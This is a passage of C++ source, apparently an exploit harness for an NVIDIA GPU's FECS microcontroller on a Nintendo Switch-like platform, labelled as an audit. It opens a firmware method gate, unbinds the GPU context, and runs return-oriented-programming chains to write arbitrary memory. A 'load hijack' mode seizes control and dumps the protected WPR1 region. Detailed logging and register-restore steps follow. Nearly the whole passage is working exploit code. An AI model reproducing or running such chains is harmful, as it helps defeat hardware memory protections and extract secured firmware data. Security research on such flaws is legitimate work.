                            const u32 cur_late = port.readRaw(kFecsCurrentCtx);
                            if (cur_late == 0u) {
                                unbind_ok = true;
                                append("  UNBOUND (late clear detected after the pump) — the proven-clean store state; reboot recommended after this run\n");
                            }
                        }
                        if (!unbind_ok && !hung) {
                            // Dispatch self-test: method 0x10001 is the next
                            // dispatch entry (0x32a5 -> 0x35b4).  Completion with
                            // any MAILBOX0 value proves the dispatcher accepts
                            // 32-bit ids (0x35b4 writes +0x409860, not MAILBOX0;
                            // the MAILBOX0=1 completion is the normal dispatch
                            // status).  Verified live: completed tries=7.
                            append("  dispatch self-test: pushing method 0x10001 (expect MAILBOX0=0x8)\n");
                            port.write(kFecsMailbox0, 0u, "MAILBOX0 clear for method 0x10001 dispatch self-test");
                            port.write(kFecsMethodData, 0u, "METHOD_DATA arg=0 for method 0x10001");
                            port.write(kFecsMethodPush, 0x10001u, "METHOD_PUSH method 0x10001 dispatch self-test");
                            u32 st10k1 = 0, tr10k1 = 0;
                            const bool seen10k1 =
                                pollRegChanged(port, kFecsMailbox0, 0u, &st10k1, &tr10k1);
                            std::snprintf(line, sizeof(line),
                                          "  dispatch self-test: %s MAILBOX0=0x%08x (tries=%u/%u) — "
                                          "32-bit id dispatch %s\n",
                                          seen10k1 ? "completed" : "TIMEOUT",
                                          st10k1, tr10k1, kPollTries,
                                          seen10k1 ? "WORKS (any completion value; 0x35b4 writes +0x409860, not MAILBOX0)"
                                                   : "DOES NOT WORK");
                            append(line);
                            const u32 mb6_final = port.read(kFecsMailbox6, "MAILBOX6 final (unbind diagnostics)");
                            const u32 cur_final = port.readRaw(kFecsCurrentCtx);
                            if (cur_final == 0u) {
                                unbind_ok = true;
                                append("  UNBOUND (late clear detected after the self-test) — the proven-clean store state; reboot recommended after this run\n");
                            }
                            std::snprintf(line, sizeof(line),
                                          "  CURRENT_CTX after self-test: 0x%08x; MAILBOX6=0x%08x %s\n",
                                          cur_final, mb6_final,
                                          unbind_ok ? "" : "— store skipped (no bit16 risk taken)");
                            append(line);
                        }
                    }
                }
            } else if (gate_opened && try_unbind) {
                append("  mode 15: FECS already unbound (CURRENT_CTX=0) — store proceeds directly\n");
            }

            deferred_only = try_unbind && unbind_attempted && unbind_ok && !hung;
            if (deferred_only) {
                // v14: the same-run post-unbind store is retired.  Tags 9ccb and
                // b7f4 both re-gated cleanly, passed the baseline 0x67, ran the
                // chain1 ROP (completion MATCH, clean CURRENT_CTX/ARB_CTX_PTR), and
                // the marker readback still hit GATE_REJECT — a delayed unload step
                // after the unbind commit closes the gate inside the store window.
                // Every store in the settled unbound state verified: 9e61, fd9d,
                // 32fc, 3fe5, de8a.
                append("  STORE DEFERRED: post-unbind same-run store retired (9ccb/b7f4 GATE_REJECT after ROP "
                       "with clean CURRENT_CTX+ARB_CTX_PTR)\n");
                append("  This run performed the unbind only; FECS is now in the proven-clean unbound state — "
                       "run FECS-D15 again to store.\n");
            }
            if (gate_opened && unbind_ok && !deferred_only) {
                // v13 settle: CURRENT_CTX==0 alone is NOT the proven-clean state —
                // tag=9ccb re-gated with ARB_CTX_PTR still held, the chain1 ROP ran
                // fine, and then the deferred unbind bookkeeping closed the gate
                // again (marker readback GATE_REJECT).  Pump until the arbiter is
                // fully idle (ARB_CTX_PTR==0 and ARB_CTX_CMD==0) — the all-zero
                // state of every proven-clean store boot (fd9d/32fc/3fe5).
                {
                    const u32 arb_now = port.readRaw(kFecsMemArbPtr);
                    const u32 arb_cmd_now = port.readRaw(kFecsMemArbCmd);
                    if (arb_now != 0u || arb_cmd_now != 0u) {
                        arb_settled_ok = false;
                        std::snprintf(line, sizeof(line),
                                      "  ARB_CTX_PTR=0x%08x ARB_CTX_CMD=0x%08x still held; pumping 0x15 "
                                      "until the deferred ctxsw bookkeeping settles\n",
                                      arb_now, arb_cmd_now);
                        append(line);
                        for (u32 i = 0; i < 40u && !arb_settled_ok; i++) {
                            if (!pingQueue(port, append, "arb settle pump")) {
                                hung = true;
                                append("  liveness ping failed during arb settle pump — reboot required\n");
                                break;
                            }
                            const u32 ptr_try = port.readRaw(kFecsMemArbPtr);
                            const u32 cmd_try = port.readRaw(kFecsMemArbCmd);
                            if (ptr_try == 0u && cmd_try == 0u) {
                                arb_settled_ok = true;
                                std::snprintf(line, sizeof(line),
                                              "  arbiter settled after %u extra pings (ARB_CTX_PTR=0) — "
                                              "proven-clean store state\n", i + 1u);
                                append(line);
                            }
                        }
                        if (!arb_settled_ok && !hung) {
                            const u32 ptr_final = port.readRaw(kFecsMemArbPtr);
                            const u32 cmd_final = port.readRaw(kFecsMemArbCmd);
                            std::snprintf(line, sizeof(line),
                                          "  ARB_CTX_PTR=0x%08x ARB_CTX_CMD=0x%08x never cleared (40 extra pings) — "
                                          "deferred unbind bookkeeping still in flight; store skipped, "
                                          "a follow-up run will store cleanly\n",
                                          ptr_final, cmd_final);
                            append(line);
                        }
                    }
                }
                if (hung) {
                    unbind_ok = false;
                } else if (!arb_settled_ok) {
                    unbind_ok = false; // store skipped cleanly, no bit16 risk taken
                }
                if (load_mode != 0u) {
                    if (!hung && unbind_ok) {
                        hijack = runLoadHijack(port, append, load_mode, mailbox6_old);
                        hung = hijack.hung;
                    }
                } else {
                    const ExtReadResult base = readTargetWord(port, target_low32, target_arg,
                                                              append, "baseline old word");
                    if (!base.seen) {
                        hung = true;
                        baseline_read_ok = false;
                        append("  baseline method 0x67 timed out; FECS stalled — reboot required\n");
                        port.read(kFecsCpuctl, "FECS CPUCTL after baseline timeout");
                        port.read(kFecsTracePc, "FECS TRACEPC after baseline timeout");
                        port.read(kFecsXferStatus, "FECS XFER_STATUS after baseline timeout");
                        port.read(kFecsMemBase, "FECS MEM_BASE after baseline timeout");
                        port.read(kFecsMemTarget, "FECS MEM_TARGET after baseline timeout");
                        logGpuMmuPgraphSnapshot(port, "baseline timeout", append);
                    } else if (base.status != 1u) {
                        append("  baseline method 0x67 did not return status 1; skipping write chain\n");
                    } else {
                        baseline_read_ok = true;
                        baseline_value = base.result;
                        port.read(kFecsHostIntStatus, "FECS HOST_INT_STATUS after baseline read");
                        if (donor_mode) {
                            // D11 proved FECS reads at Application/System DRAM return
                            // 0xffffffff silently, so the baseline is not the page's
                            // real content; derive the marker from the published
                            // sentinel instead so the donor-side re-read can
                            // distinguish "unchanged (sentinel)" from "written".
                            marker = pin_expected ^ 0xa5a55a5au;
                            if (marker == 0u || marker == pin_expected) {
                                marker = 0x5a5aa5a5u;
                            }
                            std::snprintf(line, sizeof(line),
                                          "  donor-PA store: baseline FECS read=0x%08x (D11: reads are blind here); "
                                          "marker = 0x%08x\n"
                                          "  CPU VERIFY: the authoritative check is the donor re-reading its pinned page — "
                                          "expect marker 0x%08x, sentinel 0x%08x means no write happened\n",
                                          baseline_value, marker, marker, pin_expected);
                            append(line);
                        } else {
                            anti = baseline_value ^ 0xa5a55a5au;
                            marker = (anti == baseline_value) ? ~baseline_value : anti;
                            std::snprintf(line, sizeof(line),
                                          "  baseline old word D[0x%04x] = 0x%08x; marker = 0x%08x\n",
                                          kReadScratchAddr, baseline_value, marker);
                            append(line);
                        }

                        // Refresh old MEMIF values right before the chain; the baseline
                        // method 0x67 restores the same idle values it read.  The v7
                        // chain leaves the target MEMIF configured afterwards (stock
                        // 0x57 behavior), so these old values are recorded but not
                        // restored by the chain.
                        old_memif.base = port.read(kFecsMemBase, "MEMIF MEM_BASE before chain 1");
                        old_memif.a38 = port.read(kFecsMemA38, "MEMIF +0xa38 before chain 1");
                        old_memif.a3c = port.read(kFecsMemA3c, "MEMIF +0xa3c before chain 1");
                        std::snprintf(line, sizeof(line),
                                      "  chain1 old MEMIF: base=0x%08x a38=0x%08x a3c=0x%08x\n",
                                      old_memif.base, old_memif.a38, old_memif.a3c);
                        append(line);

                        ChainOutcome o1 = runPlainXdstChain(port, append, marker,
                                                            target_mem_base, mem_target_host);
                        rop1_stack_ok = o1.stack_ok;
                        rop1_trigger_ok = o1.trigger_ok;
                        rop1_mailbox_ok = o1.mailbox_match;
                        rop1_liveness_ok = o1.liveness_ok;
                        rop1_memif_target_ok = o1.memif_target_ok;
                        if (o1.hung) {
                            hung = true;
                        } else if (o1.trigger_ok && o1.mailbox_match && o1.liveness_ok) {
                            rop1_completed = true;

                            const ExtReadResult rb1 =
                                readTargetWord(port, target_low32, target_arg, append,
                                               "readback after xdst marker");
                            if (!rb1.seen) {
                                hung = true;
                                readback_marker_timeout = true;
                                append("  readback after xdst timed out — FECS stalled; reboot required\n");
                                port.read(kFecsCpuctl, "FECS CPUCTL after readback timeout");
                                port.read(kFecsTracePc, "FECS TRACEPC after readback timeout");
                                port.read(kFecsXferStatus, "FECS XFER_STATUS after readback timeout");
                                port.read(kFecsMemBase, "FECS MEM_BASE after readback timeout");
                                port.read(kFecsMemTarget, "FECS MEM_TARGET after readback timeout");
                                logGpuMmuPgraphSnapshot(port, "readback timeout", append);
                            } else {
                                readback_marker_ok =
                                    (rb1.status == 1u && rb1.result == marker);
                                std::snprintf(line, sizeof(line),
                                              "  xdst write proof: target=0x%08x got=0x%08x expected=0x%08x %s\n",
                                              target_low32, rb1.result, marker,
                                              readback_marker_ok ? "MATCH" : "FAIL");
                                append(line);
                            }
                        }

                        if (!hung && !readback_marker_timeout && rop1_completed && !donor_mode) {
                            // Donor mode skips chain2: the baseline read is blind
                            // (0xffffffff), so there is no trustworthy old word to
                            // restore, and writing it back could clobber the marker
                            // the donor CPU re-read must verify.  The method 0x67
                            // readback saves/restores whatever MEMIF it finds, so
                            // the dirty target triple persists (stock 0x57
                            // behavior).  Chain2 (carveout mode) rewrites the whole
                            // ROP stack after the readback, so the 0x67 handler
                            // never runs above live frames.
                            if (!memifMatches(port, old_memif)) {
                                append("  MEMIF differs from old values after marker readback (target config persists, stock 0x57 style)\n");
                            }

                            ChainOutcome o2 = runPlainXdstChain(port, append, baseline_value,
                                                                target_mem_base, mem_target_host);
                            rop2_stack_ok = o2.stack_ok;
                            rop2_trigger_ok = o2.trigger_ok;
                            rop2_mailbox_ok = o2.mailbox_match;
                            rop2_liveness_ok = o2.liveness_ok;
                            rop2_memif_target_ok = o2.memif_target_ok;
                            if (o2.hung) {
                                hung = true;
                            } else if (o2.trigger_ok && o2.mailbox_match && o2.liveness_ok) {
                                rop2_completed = true;
                                const ExtReadResult rb2 =
                                    readTargetWord(port, target_low32, target_arg, append,
                                                   "readback after xdst restore");
                                if (!rb2.seen) {
                                    hung = true;
                                    readback_restore_timeout = true;
                                    append("  restore readback timed out — FECS stalled; reboot required\n");
                                    port.read(kFecsCpuctl, "FECS CPUCTL after restore timeout");
                                    port.read(kFecsTracePc, "FECS TRACEPC after restore timeout");
                                    port.read(kFecsXferStatus, "FECS XFER_STATUS after restore timeout");
                                    port.read(kFecsMemBase, "FECS MEM_BASE after restore timeout");
                                    port.read(kFecsMemTarget, "FECS MEM_TARGET after restore timeout");
                                    logGpuMmuPgraphSnapshot(port, "restore timeout", append);
                                } else {
                                    readback_restore_ok =
                                        (rb2.status == 1u && rb2.result == baseline_value);
                                    std::snprintf(line, sizeof(line),
                                                  "  xdst restore proof: target=0x%08x got=0x%08x expected(old)=0x%08x %s\n",
                                                  target_low32, rb2.result, baseline_value,
                                                  readback_restore_ok ? "MATCH" : "FAIL");
                                    append(line);
                                }
                            }
                        } else if (donor_mode && rop1_completed && !hung) {
                            append("  donor-PA mode: chain2/restore skipped; donor must re-read its pinned page for the CPU verdict\n");
                        }
                    }
                }
            }

            if (!hung && gate_opened) {
                port.write(kFecsMailbox0, 0u, "MAILBOX0 clear before method 0x68 disable");
                port.write(kFecsMethodData, 0u, "METHOD_DATA disable arg=0");
                port.write(kFecsMethodPush, kMethodIdGate, "METHOD_PUSH method 0x68 disable");
                u32 close_status = 0, close_tries = 0;
                const bool close_seen =
                    pollRegChanged(port, kFecsMailbox0, 0u, &close_status, &close_tries);
                gate_closed = close_seen && (close_status == 2u);
                std::snprintf(line, sizeof(line),
                              "  gate disable method 0x68 arg=0: status=0x%08x(tries=%u/%u) %s\n",
                              close_status, close_tries, kPollTries,
                              gate_closed ? "OK (D[0xdec]=0)" : "FAIL");
                append(line);

                if (gate_closed) {
                    port.write(kFecsMailbox4, target_low32, "MAILBOX4 for gate-closed check");
                    port.write(kFecsMailbox1, kMailboxSentinel, "MAILBOX1 sentinel for gate-closed check");
                    port.write(kFecsMailbox0, 0u, "MAILBOX0 clear for gate-closed check");
                    port.write(kFecsMethodData, target_arg, "METHOD_DATA gate-closed check");
                    port.write(kFecsMethodPush, kMethodIdExtRead, "METHOD_PUSH method 0x67 gate-closed check");
                    u32 chk_status = 0, chk_tries = 0;
                    const bool chk_seen =
                        pollRegChanged(port, kFecsMailbox0, 0u, &chk_status, &chk_tries);
                    const u32 chk_result = port.read(kFecsMailbox1, "MAILBOX1 gate-closed check result");
                    gate_closed_verified =
                        chk_seen && chk_status == 2u && chk_result == kMailboxSentinel;
                    std::snprintf(line, sizeof(line),
                                  "  post-disable method 0x67 check: status=0x%08x(tries=%u/%u) "
                                  "result=0x%08x %s\n",
                                  chk_status, chk_tries, kPollTries, chk_result,
                                  gate_closed_verified ? "OK (status 2, untouched)" : "FAIL");
                    append(line);
                }

            }

            if (!hung && gate_flag_cleared) {
                gate_flag_restored = writeDmemVia2f(port, kGateFlagAddr, kGateFlagRestore,
                                                    append, "restore D[0x200]=1");
                if (gate_flag_restored) {
                    port.write(kFecsMailbox0, 0u, "MAILBOX0 clear before restored-flag check");
                    port.write(kFecsMethodData, kGateEnableArg, "METHOD_DATA gate key restored check");
                    port.write(kFecsMethodPush, kMethodIdGate,
                               "METHOD_PUSH method 0x68 restored-flag check");
                    u32 rf_status = 0, rf_tries = 0;
                    const bool rf_seen =
                        pollRegChanged(port, kFecsMailbox0, 0u, &rf_status, &rf_tries);
                    gate_flag_restore_verified = rf_seen && rf_status == 2u;
                    std::snprintf(line, sizeof(line),
                                  "  post-restore method 0x68 key check: status=0x%08x(tries=%u/%u) %s\n",
                                  rf_status, rf_tries, kPollTries,
                                  gate_flag_restore_verified ? "OK (status 2, D[0x200]=1)" : "FAIL");
                    append(line);
                }

                // Reset the method 0x2f index register D[0xe4c]=0 (clean success path).
                port.write(kFecsMailbox0, 0u, "MAILBOX0 clear for D[0xe4c] index reset");
                port.write(kFecsMethodData, 0u, "METHOD_DATA arg=0 for D[0xe4c] reset");
                port.write(kFecsMethodPush, kMethodIdStoreIndex,
                           "METHOD_PUSH method 0x2e arg=0 index reset");
                u32 idx_val = 0, idx_tries = 0;
                index_reset_ok = pollMailbox(port, 1u, &idx_val, &idx_tries);
                std::snprintf(line, sizeof(line),
                              "  D[0xe4c] index reset: tries=%u/%u MAILBOX0=0x%08x %s\n",
                              idx_tries, kPollTries, idx_val,
                              index_reset_ok ? "OK" : "TIMEOUT");
                append(line);
            }
        }
    } else if (!preflight_ok) {
        append("  mode 12 skipped: preflight failed\n");
    } else {
        append("  mode 12 skipped: HOST_INT_STATUS initially nonzero\n");
    }

    if (!hung) {
        const u32 mmu_fault = port.read(kPfbMmuFaultStatus, "PFB MMU_FAULT_STATUS final");
        const u32 xfer_status = port.read(kFecsXferStatus, "FECS XFER_STATUS final");
        const u32 mem_base_final = port.read(kFecsMemBase, "FECS MEMIF MEM_BASE final");
        const u32 mem_a38_final = port.read(kFecsMemA38, "FECS MEMIF +0xa38 final");
        const u32 mem_a3c_final = port.read(kFecsMemA3c, "FECS MEMIF +0xa3c final");
        const u32 mem_target_final = port.read(kFecsMemTarget, "FECS MEMIF MEM_TARGET final");
        // The stock tail leaves the destination MEMIF configured (stock method
        // 0x57 does the same) and every method 0x67 readback save/restores
        // whatever it finds, so the target triple persisting is expected.
        memif_final_matches_initial =
            (mem_base_final == mem_base_initial && mem_a38_final == mem_a38_initial &&
             mem_a3c_final == mem_a3c_initial) ||
            (mem_base_final == target_mem_base && mem_a38_final == kTargetMemA38 &&
             mem_a3c_final == kTargetMemA3c);
        std::snprintf(line, sizeof(line),
                      "  final FECS/MMU state: mmu_fault=0x%08x xfer_status=0x%08x "
                      "mem_base=0x%08x a38=0x%08x a3c=0x%08x mem_target=0x%08x\n",
                      mmu_fault, xfer_status, mem_base_final, mem_a38_final, mem_a3c_final,
                      mem_target_final);
        append(line);
        if (!memif_final_matches_initial) {
            append("  final MEMIF matches neither the initial idle triple nor the expected target triple\n");
        }
        mem_target_restored = (mem_target_final == mem_target_initial);
        if (!mem_target_restored) {
            port.write(kFecsMemTarget, mem_target_initial, "FECS MEMIF MEM_TARGET restore");
            mem_target_restored =
                (port.read(kFecsMemTarget, "FECS MEMIF MEM_TARGET restore readback") ==
                 mem_target_initial);
        }
    } else {
        append("  FECS hung or chain failed; skipping method cleanup and D[0x200]/gate restore — REBOOT REQUIRED\n");
    }

    if (enable_written && !enable_restored && (port.readRaw(kFecsHostIntStatus) & 1u) == 0u) {
        port.write(kFecsHostIntEnable, hostint_enable, "HOST_INT_ENABLE restore initial");
        enable_restored =
            (port.read(kFecsHostIntEnable, "HOST_INT_ENABLE restore readback") == hostint_enable);
    }
    if (mailbox_touched) {
        port.write(kFecsMailbox6, mailbox6_old, "MAILBOX6 restore initial value");
        const u32 mb6_rb = port.read(kFecsMailbox6, "MAILBOX6 restore readback");
        port.write(kFecsMailbox4, mailbox4_old, "MAILBOX4 restore initial value");
        const u32 mb4_rb = port.read(kFecsMailbox4, "MAILBOX4 restore readback");
        port.write(kFecsMailbox2, mailbox2_old, "MAILBOX2 restore initial value");
        const u32 mb2_rb = port.read(kFecsMailbox2, "MAILBOX2 restore readback");
        port.write(kFecsMailbox1, mailbox1_old, "MAILBOX1 restore initial value");
        const u32 mb1_rb = port.read(kFecsMailbox1, "MAILBOX1 restore readback");
        port.write(kFecsMailbox0, mailbox0_old, "MAILBOX0 restore initial value");
        const u32 mb0_rb = port.read(kFecsMailbox0, "MAILBOX0 restore readback");
        mailbox_restored = (mb6_rb == mailbox6_old && mb4_rb == mailbox4_old &&
                            mb2_rb == mailbox2_old && mb1_rb == mailbox1_old &&
                            mb0_rb == mailbox0_old);
        std::snprintf(line, sizeof(line),
                      "  mailbox restore: mb0=0x%08x(want 0x%08x) mb1=0x%08x(want 0x%08x) "
                      "mb2=0x%08x(want 0x%08x) mb4=0x%08x(want 0x%08x) mb6=0x%08x(want 0x%08x) %s\n",
                      mb0_rb, mailbox0_old, mb1_rb, mailbox1_old, mb2_rb, mailbox2_old,
                      mb4_rb, mailbox4_old, mb6_rb, mailbox6_old,
                      mailbox_restored ? "OK" : "MISMATCH");
        append(line);
    } else {
        mailbox_restored = true;
    }

    const u32 hostint_final = port.read(kFecsHostIntStatus, "FECS HOST_INT_STATUS final");
    status_clean = (hostint_final == hostint_before);
    if (!hung) {
        const u32 st_after = port.read(kFecsHostIntStatus, "HOST_INT_STATUS post-methods");
        if (st_after != 0u) {
            port.write(kFecsHostIntClear, st_after, "HOST_INT_CLEAR post-method status");
            for (u32 i = 1; i <= kPollTries; i++) {
                if (port.readRaw(kFecsHostIntStatus) == 0u)
                    break;
                svcSleepThread(1000000ULL);
            }
            const u32 st_clear = port.read(kFecsHostIntStatus, "HOST_INT_STATUS after clear");
            status_clean = (st_clear == hostint_before);
        } else {
            status_clean = (st_after == hostint_before);
        }
    }

    if (load_mode != 0u) {
        const bool cleanup_ok = gate_closed && gate_flag_restored && gate_flag_restore_verified &&
                                index_reset_ok && mem_target_restored && enable_restored &&
                                mailbox_restored && status_clean;
        const bool want_wpr = (load_mode == 30u);
        const bool ok = preflight_ok && int_masked && gate_opened && !hung &&
                        hijack.control_ok && (!want_wpr || hijack.wpr_words == kWprDumpWords) &&
                        cleanup_ok;
        std::snprintf(line, sizeof(line),
                      "  [FECS SUMMARY mode=%u load hijack]\n"
                      "    preflight=%s host_int_mask=%s gate_enable=%s ctx_unbind=%s\n"
                      "    no_context=%s\n"
                      "    control_non_bit31_load=%s%s\n"
                      "    wpr1_dump=%s (%u/%u words)\n"
                      "    cleanup=%s (gate=%s flag=%s index=%s mem_target=%s enable=%s mailbox=%s status=%s)\n"
                      "  FECS RESULT: %s\n",
                      load_mode, preflight_ok ? "OK" : "FAIL",
                      checkWord(enable_written, int_masked),
                      checkWord(gate_flag_cleared, gate_opened),
                      unbind_attempted ? (unbind_ok ? "UNBOUND" : "FAILED") : "not-needed",
                      deferred_only ? "DEFERRED (unbind done — run this test again)"
                                    : (hijack.context_free ? "OK" : "NO"),
                      hijack.control_ok ? "OK via " : "FAIL",
                      hijack.control_ok ? kLoadVariants[hijack.variant].name : "",
                      !want_wpr ? "n/a (control only)" : (hijack.wpr_ran ? "RAN" : "NOT RUN"),
                      hijack.wpr_words, want_wpr ? kWprDumpWords : 0u,
                      cleanup_ok ? "OK" : "FAIL", gate_closed ? "OK" : "FAIL",
                      gate_flag_restore_verified ? "OK" : "FAIL", index_reset_ok ? "OK" : "FAIL",
                      mem_target_restored ? "OK" : "FAIL", checkWord(enable_written, enable_restored),
                      mailbox_restored ? "OK" : "FAIL", status_clean ? "OK" : "FAIL",
                      deferred_only ? "DEFERRED (run again)" : (ok ? "OK" : "NOT OK"));
        append(line);
        return;
    }

    const bool overall_ok =
        preflight_ok && int_masked && mailbox_selftest_ok && liveness_ping_ok &&
        host_int_set_clear_ok && gate_flag_cleared && gate_opened && !hung &&
        baseline_read_ok && rop1_completed && rop1_stack_ok && rop1_trigger_ok &&
        rop1_mailbox_ok && rop1_liveness_ok && rop1_memif_target_ok &&
        readback_marker_ok &&
        rop2_completed && rop2_stack_ok && rop2_trigger_ok && rop2_mailbox_ok &&
        rop2_liveness_ok && rop2_memif_target_ok &&
        readback_restore_ok && gate_closed &&
        gate_closed_verified && gate_flag_restored && gate_flag_restore_verified &&
        index_reset_ok && memif_final_matches_initial && mem_target_restored &&
        enable_restored && mailbox_restored && status_clean;

    const char* unbind_note =
        !try_unbind ? "n/a"
        : (!unbind_attempted ? (arb_settled_ok ? "not-needed (no bound context)"
                                               : "not-needed (arbiter busy; store skipped)")
        : (unbind_ok ? (deferred_only ? "UNBOUND (store deferred — run D15 again to store)"
                                      : "UNBOUND (reboot recommended)")
                     : "FAILED (store skipped)"));

    if (hung) {
        append("  REBOOT REQUIRED after chain/poll timeout before any further FECS test\n");
    } else if (overall_ok) {
        append("  NOTE: main sp/r0..r4 were restored exactly by the ROP epilogue; "
               "method 0x67 verified both xdst write and restore.\n");
    }

    std::snprintf(line, sizeof(line),
                  "  [FECS SUMMARY mode=12]\n"
                  "    preflight=%s\n"
                  "    host_int_mask=%s\n"
                  "    mailbox_selftest=%s\n"
                  "    host_int_set_clear=%s\n"
                  "    gate_flag_D200_clear=%s\n"
                  "    method_0x68_gate_enable=%s\n"
                  "    ctx_unbind=%s\n"
                  "    baseline_method_0x67_read=%s old=0x%08x marker=0x%08x\n"
                  "    chain1_stack=%s\n"
                  "    chain1_trigger=%s\n"
                  "    chain1_mailbox_done=%s\n"
                  "    chain1_liveness=%s\n"
                  "    chain1_memif_target=%s\n"
                  "    readback_after_xdst=%s\n"
                  "    chain2_stack=%s\n"
                  "    chain2_trigger=%s\n"
                  "    chain2_mailbox_done=%s\n"
                  "    chain2_liveness=%s\n"
                  "    chain2_memif_target=%s\n"
                  "    readback_after_restore=%s\n"
                  "    gate_disable=%s\n"
                  "    gate_disable_verified=%s\n"
                  "    gate_flag_D200_restore=%s\n"
                  "    gate_flag_restore_verified=%s\n"
                  "    method_0x2f_index_reset=%s\n"
                  "    memif_final_matches_initial=%s\n"
                  "    mem_target_restore=%s\n"
                  "    host_int_enable_restore=%s\n"
                  "    mailbox_restore=%s\n"
                  "    host_int_status_clean=%s\n"
                  "  FECS RESULT: %s\n",
                  preflight_ok ? "OK" : "FAIL",
                  checkWord(enable_written, int_masked),
                  mailbox_selftest_ok ? "OK" : "FAIL",
                  checkWord(enable_written, host_int_set_clear_ok),
                  checkWord(host_int_set_clear_ok, gate_flag_cleared),
                  checkWord(gate_flag_cleared, gate_opened),
                  unbind_note,
                  deferred_only ? "NOT RUN (store deferred)"
                                : checkWord(baseline_read_ok, baseline_read_ok),
                  baseline_value, marker,
                  checkWord(rop1_completed, rop1_stack_ok),
                  checkWord(rop1_stack_ok, rop1_trigger_ok),
                  checkWord(rop1_trigger_ok, rop1_mailbox_ok),
                  checkWord(rop1_mailbox_ok, rop1_liveness_ok),
                  checkWord(rop1_liveness_ok, rop1_memif_target_ok),
                  readback_marker_ok ? "OK (marker matched)"
                      : (deferred_only ? "NOT RUN (store deferred)"
                                       : (readback_marker_timeout ? "TIMEOUT" : "FAIL")),
                  checkWord(rop2_completed, rop2_stack_ok),
                  checkWord(rop2_stack_ok, rop2_trigger_ok),
                  checkWord(rop2_trigger_ok, rop2_mailbox_ok),
                  checkWord(rop2_mailbox_ok, rop2_liveness_ok),
                  checkWord(rop2_liveness_ok, rop2_memif_target_ok),
                  readback_restore_ok ? "OK (old restored)" :
                      (deferred_only ? "NOT RUN (store deferred)" :
                       (readback_restore_timeout ? "TIMEOUT" : "FAIL")),
                  gate_closed ? "OK" : "FAIL",
                  deferred_only ? "n/a (deferred run; gate state churns post-unbind)"
                                : (gate_closed_verified ? "OK" : "FAIL"),
                  gate_flag_restored ? "OK" : "FAIL",
                  gate_flag_restore_verified ? "OK" : "FAIL",
                  checkWord(gate_flag_restored, index_reset_ok),
                  deferred_only ? "n/a (deferred run)"
                                : (memif_final_matches_initial ? "OK" : "FAIL"),
                  mem_target_restored ? "OK" : "FAIL",
                  checkWord(enable_written, enable_restored),
                  mailbox_restored ? "OK" : "FAIL",
                  status_clean ? "OK" : "FAIL",
                  deferred_only ? "DEFERRED (unbind done; run D15 again to store)"
                                : (overall_ok ? "OK" : "NOT OK"));
    append(line);
}

} // namespace nvgpu_audit
